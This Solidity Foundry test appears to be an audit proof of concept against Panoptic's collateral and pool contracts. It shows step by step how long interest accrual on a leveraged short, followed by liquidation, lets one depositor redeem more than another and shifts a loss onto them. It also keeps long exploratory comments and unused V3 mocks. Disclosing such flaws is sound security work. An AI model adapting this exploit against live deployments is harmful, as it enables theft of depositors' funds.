// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import {PanopticPool} from "@contracts/PanopticPool.sol";
import {SemiFungiblePositionManager} from "@contracts/SemiFungiblePositionManagerV4.sol";
import {CollateralTracker} from "@contracts/CollateralTracker.sol";
import {RiskEngine} from "@contracts/RiskEngine.sol";
import {BuilderFactory} from "@contracts/RiskEngine.sol";
import {PanopticHelper} from "@test_periphery/PanopticHelper.sol";
import {PanopticMath} from "@libraries/PanopticMath.sol";
import {Math} from "@libraries/Math.sol";
import {Errors} from "@libraries/Errors.sol";
import {LeftRightUnsigned, LeftRightSigned} from "@types/LeftRight.sol";
import {TokenId} from "@types/TokenId.sol";
import {MarketState} from "@types/MarketState.sol";
import {OraclePack} from "@types/OraclePack.sol";
import {LiquidityChunk} from "@types/LiquidityChunk.sol";
import {RiskParameters} from "@types/RiskParameters.sol";
import {PositionBalance, PositionBalanceLibrary} from "@types/PositionBalance.sol";
import {Constants} from "@libraries/Constants.sol";
import {IERC20Partial} from "@tokens/interfaces/IERC20Partial.sol";
import {TickMath} from "v3-core/libraries/TickMath.sol";
import {ClonesWithImmutableArgs} from "clones-with-immutable-args/ClonesWithImmutableArgs.sol";
import {IUniswapV3Pool} from "v3-core/interfaces/IUniswapV3Pool.sol";
import {IUniswapV3Factory} from "v3-core/interfaces/IUniswapV3Factory.sol";
import {ISwapRouter} from "v3-periphery/interfaces/ISwapRouter.sol";
import {ISemiFungiblePositionManager} from "@contracts/interfaces/ISemiFungiblePositionManager.sol";
import {PoolId} from "v4-core/types/PoolId.sol";
import {PoolKey} from "v4-core/types/PoolKey.sol";
import {IPoolManager} from "v4-core/interfaces/IPoolManager.sol";
import {Currency} from "v4-core/types/Currency.sol";
import {PoolManager} from "v4-core/PoolManager.sol";
import {IHooks} from "v4-core/interfaces/IHooks.sol";
import {V4RouterSimple} from "./testUtils/V4RouterSimple.sol";
import {PositionUtils, MiniPositionManager} from "./testUtils/PositionUtils.sol";
import {ERC20S} from "./testUtils/ERC20S.sol";
import {LiquidityAmounts} from "@uniswap/v3-periphery/contracts/libraries/LiquidityAmounts.sol";

// --- MOCKS ---

contract MockUniswapV3Factory {
    mapping(address => mapping(address => mapping(uint24 => address))) public getPool;

    function createPool(address tokenA, address tokenB, uint24 fee) external returns (address pool) {
        // no-op
    }

    function setPool(address tokenA, address tokenB, uint24 fee, address pool) external {
        getPool[tokenA][tokenB][fee] = pool;
        getPool[tokenB][tokenA][fee] = pool;
    }
}

interface IUniswapV3MintCallback {
    function uniswapV3MintCallback(
        uint256 amount0Owed,
        uint256 amount1Owed,
        bytes calldata data
    ) external;
}

contract MockUniswapV3Pool {
    address public token0;
    address public token1;
    uint24 public fee;
    int24 public tickSpacing;
    uint128 public liquidity;
    uint160 public sqrtPriceX96;
    int24 public tick;

    struct PositionInfo {
        uint128 liquidity;
        uint256 feeGrowthInside0LastX128;
        uint256 feeGrowthInside1LastX128;
        uint128 tokensOwed0;
        uint128 tokensOwed1;
    }
    mapping(bytes32 => PositionInfo) public positions;

    constructor(address _token0, address _token1, uint24 _fee, int24 _tickSpacing, uint160 _sqrtPriceX96, int24 _tick) {
        token0 = _token0;
        token1 = _token1;
        fee = _fee;
        tickSpacing = _tickSpacing;
        sqrtPriceX96 = _sqrtPriceX96;
        tick = _tick;
    }

    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint8, bool) {
        return (sqrtPriceX96, tick, 0, 0, 0, 0, true);
    }

    function mint(
        address recipient,
        int24 tickLower,
        int24 tickUpper,
        uint128 amount,
        bytes calldata data
    ) external returns (uint256 amount0, uint256 amount1) {
        (amount0, amount1) = LiquidityAmounts.getAmountsForLiquidity(
            sqrtPriceX96,
            TickMath.getSqrtRatioAtTick(tickLower),
            TickMath.getSqrtRatioAtTick(tickUpper),
            amount
        );

        if (amount0 > 0 || amount1 > 0) {
             IUniswapV3MintCallback(msg.sender).uniswapV3MintCallback(amount0, amount1, data);
        }

        liquidity += amount;

        // Update tokens in pool (mock transfer receive)
        // In real pool, tokens are transferred in callback.
        // We assume they are here now.
    }

    function burn(
        int24 tickLower,
        int24 tickUpper,
        uint128 amount
    ) external returns (uint256 amount0, uint256 amount1) {
        (amount0, amount1) = LiquidityAmounts.getAmountsForLiquidity(
            sqrtPriceX96,
            TickMath.getSqrtRatioAtTick(tickLower),
            TickMath.getSqrtRatioAtTick(tickUpper),
            amount
        );
        liquidity -= amount;

        // Mock sending back tokens
        // Check if we have enough balance to send
        if (amount0 > 0) {
            ERC20S(token0).mint(msg.sender, amount0); // Mint to simulate paying back
        }
        if (amount1 > 0) {
            ERC20S(token1).mint(msg.sender, amount1);
        }
    }

    function collect(
        address recipient,
        int24 tickLower,
        int24 tickUpper,
        uint128 amount0Requested,
        uint128 amount1Requested
    ) external returns (uint128 amount0, uint128 amount1) {
        amount0 = amount0Requested;
        amount1 = amount1Requested;
        // Mint to pay
        if (amount0 > 0) ERC20S(token0).mint(recipient, amount0);
        if (amount1 > 0) ERC20S(token1).mint(recipient, amount1);
    }

    function feeGrowthGlobal0X128() external view returns (uint256) { return 0; }
    function feeGrowthGlobal1X128() external view returns (uint256) { return 0; }

    function setSlot0(uint160 _sqrtPriceX96, int24 _tick) external {
        sqrtPriceX96 = _sqrtPriceX96;
        tick = _tick;
    }
}

contract MockERC20 is ERC20S {
    constructor(string memory _name, string memory _symbol, uint8 _decimals) ERC20S(_name, _symbol, _decimals) {}
}

// --- HARNESSES ---

contract CollateralTrackerHarness is CollateralTracker, PositionUtils, MiniPositionManager {
    constructor() CollateralTracker(10) {
        bytes32 slot = keccak256("panoptic.utilization.snapshot");
        assembly {
            tstore(slot, 0)
        }
    }
    function initalized() external view returns (bool) { return s_initialized; }
    function _inAMM() external view returns (uint256) { return s_assetsInAMM; }
    function _poolAssets() external view returns (uint256) { return s_depositedAssets; }
    function _marketState() external view returns (uint256) { return MarketState.unwrap(s_marketState); }
    function burnShares(address owner, uint256 shares) external { _burn(owner, shares); }
    function mintShares(address owner, uint256 shares) external { _mint(owner, shares); }
    function setPoolAssets(uint256 amount) external { s_depositedAssets = uint128(amount); }
    function setInAMM(int128 amount) external { s_assetsInAMM = uint128(int128(s_assetsInAMM) + amount); }
    function setBalance(address owner, uint256 amount) external { balanceOf[owner] = amount; }
    function wipeUtilizationSlot() external {
        bytes32 slot = keccak256("panoptic.utilization.snapshot");
        assembly { tstore(slot, 0) }
    }
}

contract PanopticPoolHarness is PanopticPool {
    constructor(SemiFungiblePositionManager _SFPM) PanopticPool(ISemiFungiblePositionManager(address(_SFPM))) {}
    function delegate(address delegatee, CollateralTracker collateralToken) external { collateralToken.delegate(delegatee); }
    function refund(address delegator, address delegatee, int256 requestedAmount, CollateralTracker collateralToken) external { collateralToken.refund(delegator, delegatee, requestedAmount); }
    function revoke(address delegatee, CollateralTracker collateralToken) external { collateralToken.revoke(delegatee); }
    function positionBalance(address account, TokenId tokenId) external view returns (PositionBalance balanceAndUtilizations) { balanceAndUtilizations = s_positionBalance[account][tokenId]; }
    function setPositionsHash(address user, uint256 hash) external { s_positionsHash[user] = hash; }
}

contract SemiFungiblePositionManagerHarness is SemiFungiblePositionManager {
    constructor(IPoolManager _manager) SemiFungiblePositionManager(_manager, 10 ** 13, 10 ** 13, 0) {}
    function accountLiquidity(bytes32 positionKey) external view returns (LeftRightUnsigned shortAndNetLiquidity) { return s_accountLiquidity[positionKey]; }
}

contract RiskEngineHarness is RiskEngine {
    constructor(uint256 crossBuffer0, uint256 crossBuffer1, address guardian, address builderFactory) RiskEngine(crossBuffer0, crossBuffer1, guardian, builderFactory) {}
}

contract PoC_BadDebt is Test, PositionUtils {
    using Math for uint256;

    address Alice = makeAddr("Alice");
    address Bob = makeAddr("Bob");
    address Carol = makeAddr("Carol");
    address Liquidator = makeAddr("Liquidator");
    address Swapper = makeAddr("Swapper");

    MockUniswapV3Pool pool;
    MockUniswapV3Factory factory;

    uint64 poolId;
    uint8 vegoid = 4;
    address token0;
    address token1;
    uint24 fee = 500;
    int24 tickSpacing = 10;
    int24 currentTick = 200000;
    uint160 currentSqrtPriceX96;

    PanopticPoolHarness panopticPool;
    RiskEngineHarness riskEngine;
    SemiFungiblePositionManagerHarness sfpm;
    CollateralTrackerHarness collateralToken0;
    CollateralTrackerHarness collateralToken1;
    IPoolManager manager;
    V4RouterSimple routerV4;
    PoolKey poolKey;

    function setUp() public {
        // Setup Mocks
        token0 = address(new MockERC20("Token0", "T0", 18));
        token1 = address(new MockERC20("Token1", "T1", 18));
        if (token0 > token1) (token0, token1) = (token1, token0);

        currentSqrtPriceX96 = TickMath.getSqrtRatioAtTick(currentTick);
        pool = new MockUniswapV3Pool(token0, token1, fee, tickSpacing, currentSqrtPriceX96, currentTick);
        factory = new MockUniswapV3Factory();
        factory.setPool(token0, token1, fee, address(pool));

        _initWorld();
    }

    function _initWorld() internal {
        poolKey = PoolKey(Currency.wrap(token0), Currency.wrap(token1), fee, tickSpacing, IHooks(address(0)));

        poolId = uint40(uint256(PoolId.unwrap(poolKey.toId()))) + uint64(uint256(vegoid) << 40);
        poolId += uint64(uint24(tickSpacing)) << 48;

        manager = new PoolManager(address(0));
        routerV4 = new V4RouterSimple(manager);

        // We use IUniswapV3Factory(address(factory)) which calls getPool
        // We need to etch the mock factory code to the address expected?
        // No, we passed factory address to SFPM constructor in REAL code.
        // But here we are using `SemiFungiblePositionManagerHarness`.
        // The real `SemiFungiblePositionManager` takes `IUniswapV3Factory` in constructor.
        // Wait, SFPM constructor takes `IUniswapV3Factory` in V3 code?
        // In `SemiFungiblePositionManager.sol` (V3): `constructor(IUniswapV3Factory _factory, ...)`
        // In `SemiFungiblePositionManagerV4.sol` (V4): `constructor(IPoolManager poolManager, ...)`
        // The file `test/foundry/core/CollateralTracker.t.sol` imported `SemiFungiblePositionManagerV4.sol`.
        // So we are testing V4 SFPM.
        // V4 SFPM interacts with `IPoolManager`.
        // But `CollateralTracker` interacts with V3 pools?
        // `CollateralTracker` constructor takes `PanopticPool`, etc.
        // `CollateralTracker.initialize` sets `s_depositedAssets`.
        // `SemiFungiblePositionManagerV4.initializeAMMPool` takes `PoolKey`.
        // It does not use Uniswap V3 Factory.
        // It checks `V4StateReader.getSqrtPriceX96(POOL_MANAGER_V4, idV4)`.

        // Ah, I should use V4 mocks for pool manager.
        // `PoolManager` is from `v4-core`. `V4RouterSimple` interacts with it.
        // So I don't need `MockUniswapV3Factory` for V4 SFPM?
        // But `CollateralTracker.t.sol` uses `IUniswapV3Pool`.
        // Why?
        // `CollateralTracker.t.sol` seems to test a V3 setup or V4?
        // It imports `SemiFungiblePositionManagerV4.sol` as `SemiFungiblePositionManager`.
        // `CollateralTracker` imports `SemiFungiblePositionManager` interface.
        // The contract under test `CollateralTracker.sol` imports `IPoolManager` from V4.
        // And `PanopticPool.sol` imports `IPoolManager`.
        // So this is Panoptic V4?
        // The files in scope include `SemiFungiblePositionManager.sol` AND `SemiFungiblePositionManagerV4.sol`.
        // The `CollateralTracker.sol` I read has `IPoolManager` import.
        // So it supports V4.

        // If I am testing `CollateralTracker` + `PanopticPool` + `SFPM V4`.
        // I need to use `PoolManager` (V4).
        // I don't need `MockUniswapV3Pool`.

        // `CollateralTracker.t.sol` creates `PoolManager`.
        // It initializes it.
        // So I should follow that.

        // `PoolManager` requires `Currency`.
        // `manager.initialize(poolKey, currentSqrtPriceX96)`.

        vm.startPrank(Swapper);
        MockERC20(token0).mint(Swapper, type(uint248).max);
        MockERC20(token1).mint(Swapper, type(uint248).max);

        IERC20Partial(token0).approve(address(routerV4), type(uint256).max);
        IERC20Partial(token1).approve(address(routerV4), type(uint256).max);

        manager.initialize(poolKey, currentSqrtPriceX96);
        routerV4.modifyLiquidity(address(0), poolKey, (TickMath.MIN_TICK / tickSpacing) * tickSpacing, (TickMath.MAX_TICK / tickSpacing) * tickSpacing, 1_000_000 ether);

        sfpm = new SemiFungiblePositionManagerHarness(manager);
        sfpm.initializeAMMPool(poolKey, vegoid);

        riskEngine = new RiskEngineHarness(10_000_000, 10_000_000, address(0), address(0));

        bytes32 salt = bytes32(abi.encodePacked(uint80(uint160(address(this)) >> 80), uint40(uint256(PoolId.unwrap(poolKey.toId())) >> 120), uint40(uint160(address(riskEngine)) >> 120), uint96(0)));

        PanopticPoolHarness predictedPool = PanopticPoolHarness(ClonesWithImmutableArgs.addressOfClone3(salt));
        CollateralTrackerHarness collateralImpl = new CollateralTrackerHarness();

        address t0 = address(uint160(poolKey.currency0.toId()));
        address t1 = address(uint160(poolKey.currency1.toId()));

        collateralToken0 = CollateralTrackerHarness(ClonesWithImmutableArgs.clone2(address(collateralImpl), abi.encodePacked(predictedPool, true, t0, t0, t1, riskEngine, manager, fee)));
        collateralToken1 = CollateralTrackerHarness(ClonesWithImmutableArgs.clone2(address(collateralImpl), abi.encodePacked(predictedPool, false, t1, t0, t1, riskEngine, manager, fee)));

        panopticPool = PanopticPoolHarness(ClonesWithImmutableArgs.clone3(address(new PanopticPoolHarness(sfpm)), abi.encodePacked(collateralToken0, collateralToken1, riskEngine, manager, poolId, abi.encode(poolKey)), salt));

        panopticPool.initialize();
        collateralToken0.initialize();
        collateralToken1.initialize();
        vm.stopPrank();
    }

    function _grantTokens(address recipient, uint256 amount) internal {
        MockERC20(token0).mint(recipient, amount);
        MockERC20(token1).mint(recipient, amount);
        vm.startPrank(recipient);
        IERC20Partial(token0).approve(address(collateralToken0), type(uint256).max);
        IERC20Partial(token1).approve(address(collateralToken1), type(uint256).max);
        vm.stopPrank();
    }

    function mintOptions(
        PanopticPool pp,
        TokenId[] memory positionIdList,
        uint128 positionSize,
        int24 tickLimitLow,
        int24 tickLimitHigh
    ) internal {
        uint128[] memory sizeList = new uint128[](1);
        TokenId[] memory mintList = new TokenId[](1);
        int24[3][] memory tickAndSpreadLimits = new int24[3][](1);

        TokenId tokenId = positionIdList[positionIdList.length - 1];
        sizeList[0] = positionSize;
        mintList[0] = tokenId;
        tickAndSpreadLimits[0][0] = tickLimitLow;
        tickAndSpreadLimits[0][1] = tickLimitHigh;
        tickAndSpreadLimits[0][2] = int24(0); // effectiveLiquidityLimitX32 = 0

        pp.dispatch(mintList, positionIdList, sizeList, tickAndSpreadLimits, true, 0);
        collateralToken0.wipeUtilizationSlot();
        collateralToken1.wipeUtilizationSlot();
    }

    function test_BadDebtInflation() public {
        uint256 lpAmount = 1_000_000 ether;
        uint256 carolAmount = 100_000 ether;

        // 1. Alice and Bob provide liquidity
        _grantTokens(Alice, lpAmount);
        vm.prank(Alice);
        collateralToken0.deposit(lpAmount, Alice);

        _grantTokens(Bob, lpAmount);
        vm.prank(Bob);
        collateralToken0.deposit(lpAmount, Bob);

        // 2. Carol provides collateral and opens a short position
        _grantTokens(Carol, carolAmount);
        vm.prank(Carol);
        collateralToken0.deposit(carolAmount, Carol);

        // Create a short position (selling put/call)
        // OTM Sell: strike > currentTick for call
        // currentTick is 200000. tickSpacing is 10.
        int24 strike = (currentTick / tickSpacing) * tickSpacing + 100 * tickSpacing;
        int24 width = 2;
        TokenId tokenId = TokenId.wrap(0).addPoolId(poolId).addLeg(0, 1, 1, 0, 0, 0, strike, width); // asset=0, optionRatio=1, isLong=0 (short), tokenType=0

        TokenId[] memory positionIdList = new TokenId[](1);
        positionIdList[0] = tokenId;

        vm.startPrank(Carol);
        // Mint a large position to maximize borrowing/utilization
        // With 100k collateral, max borrow?
        // Collateral ratio is 20% (0.2).
        // So can borrow 5x collateral. 500k.
        uint128 positionSize = 250_000 ether;
        mintOptions(panopticPool, positionIdList, positionSize, TickMath.MIN_TICK, TickMath.MAX_TICK);
        vm.stopPrank();

        // 3. Fast forward to accrue interest
        vm.warp(block.timestamp + 3650 days);

        // Force update interest
        collateralToken0.accrueInterest();

        uint128 owed = collateralToken0.owedInterest(Carol);
        console2.log("Interest owed by Carol:", owed);
        console2.log("Carol Assets:", collateralToken0.assetsOf(Carol));

        // 4. Liquidate Carol
        _grantTokens(Liquidator, 1 ether);
        TokenId[] memory liquidatorList = new TokenId[](0);

        vm.startPrank(Liquidator);
        try panopticPool.dispatchFrom(
            liquidatorList,
            Carol,
            positionIdList,
            new TokenId[](0),
            LeftRightUnsigned.wrap(0).addToRightSlot(1).addToLeftSlot(1)
        ) {
            console2.log("Liquidation successful");
        } catch Error(string memory reason) {
            console2.log("Liquidation failed:", reason);
        } catch (bytes memory) {
            console2.log("Liquidation failed (bytes)");
        }
        vm.stopPrank();

        // 5. Check bad debt
        uint256 unrealizedGlobal = collateralToken0.unrealizedGlobalInterest();
        console2.log("Unrealized Global Interest:", unrealizedGlobal);

        uint256 totalAssets = collateralToken0.totalAssets();
        uint256 totalSupply = collateralToken0.totalSupply();
        console2.log("Total Assets:", totalAssets);
        console2.log("Total Supply:", totalSupply);

        // 6. Alice withdraws
        vm.startPrank(Alice);
        uint256 aliceShares = collateralToken0.balanceOf(Alice);

        collateralToken0.redeem(aliceShares, Alice, Alice);
        uint256 aliceFinalBalance = MockERC20(token0).balanceOf(Alice);
        console2.log("Alice Final Balance:", aliceFinalBalance);

        vm.stopPrank();

        // 7. Bob withdraws
        vm.startPrank(Bob);
        uint256 bobShares = collateralToken0.balanceOf(Bob);

        collateralToken0.redeem(bobShares, Bob, Bob);
        uint256 bobFinalBalance = MockERC20(token0).balanceOf(Bob);
        console2.log("Bob Final Balance:", bobFinalBalance);
        vm.stopPrank();

        // Assert bad debt exists
        // Alice should have profited (stolen from Bob)
        assertGt(aliceFinalBalance, 1_050_000 ether, "Alice should have profited");
        assertLt(bobFinalBalance, 1_000_000 ether, "Bob should have lost funds");
    }
}
